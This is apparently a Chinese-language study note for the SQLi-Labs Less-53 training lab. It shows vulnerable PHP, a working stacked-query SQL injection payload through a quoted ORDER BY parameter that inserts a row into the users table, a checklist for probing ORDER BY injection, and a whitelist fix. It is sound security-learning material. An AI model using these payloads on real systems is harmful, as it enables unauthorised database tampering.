# SQLi-Labs Less-53 ORDER BY 堆叠注入（盲 + 单引号） 通关笔记

> L53 = L52 加单引号。
>
> 这是 ORDER BY 系列的最后一关。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLI-Labs |
| 关卡 | Less-53 (ORDER BY - Stacked Query - Blind - String) |
| 地址 | `http://localhost/sqli-labs/Less-53/?sort=1` |
| 类型 | 字符型 + ORDER BY |
| 闭合 | `'` |
| 报错输出 | ❌ 没有 |

---

## 二、后台代码

```php
$sql = "SELECT * FROM users ORDER BY '$id'";

if (mysqli_multi_query($con1, $sql)) {
    // 无输出
}
```

---

## 三、我的解题步骤

### 步骤 1：判断闭合

**没有报错 → 按 L49/L51 的规律，这关是 `'`。**

### 步骤 2：堆叠写入

```
?sort=1'; insert into users(id,username,password) values(90,0x733533,0x733533) -- 
```

> `0x733533` = `s53`

**数据库确认：**

```
id=90, username=s53
```

**实测成功。**

### 步骤 3：清理

```sql
delete from security.users where id=90;
```

---

## 四、原理分析

### 4.1 ORDER BY 系列的完整地图

| 关卡 | 闭合 | 报错 | 能力 |
| --- | --- | --- | --- |
| L46 | 无 | ✅ | 读（报错注入） |
| L47 | `'` | ✅ | 读（报错注入） |
| L48 | 无 | ❌ | 读（时间盲注） |
| L49 | `'` | ❌ | 读（时间盲注） |
| L50 | 无 | ✅ | **读 + 写** |
| L51 | `'` | ✅ | **读 + 写** |
| L52 | 无 | ❌ | **写**（读要靠盲注） |
| **L53** | **`'`** | **❌** | **写**（读要靠盲注） |

**八个关卡 = 2（闭合）× 2（报错）× 2（堆叠）。**

### 4.2 这张表的用法

**遇到 ORDER BY 注入时：**

```
1. 试 ' → 能不能闭合
2. 试 updatexml → 有没有报错
3. 试 ; insert → 是不是 multi_query
```

**三个问题答完，就知道能用什么手法。**

---

## 五、踩坑

### 坑 1：忘了引号

**L53 需要 `'`。**

### 坑 2：等报错

**没有。**

### 坑 3：不验证

**堆叠不回显。**

---

## 六、防御

```php
$allow = ['1','2','3'];
if (!in_array($sort, $allow, true)) $sort = '1';
$sql = "SELECT * FROM users ORDER BY $sort";
```

**ORDER BY 是"标识符位置"，不能用占位符，只能白名单。**

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'` |
| 报错 | 无 |
| 能写 | ✅ |
| payload | `?sort=1'; insert ... -- ` |

**一句话**：

> **L53 是 ORDER BY 系列的收尾——全盲，但依然能改数据。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
